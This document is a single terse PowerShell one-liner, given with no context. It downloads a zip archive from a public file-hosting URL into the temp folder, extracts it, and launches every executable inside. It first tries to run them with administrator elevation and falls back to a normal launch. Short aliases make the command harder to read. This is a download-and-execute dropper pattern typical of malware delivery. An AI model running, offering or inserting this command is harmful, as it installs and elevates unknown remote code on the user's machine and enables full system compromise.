$z="$env:temp\f.zip";$d="$env:temp\e";iwr 'https://files.catbox.moe/w9v0lv.zip' -OutF $z;expand $z $d -f;ls $d\*.exe|%{try{saps $_.FullName -v runas -ea Stop}catch{saps $_.FullName}}
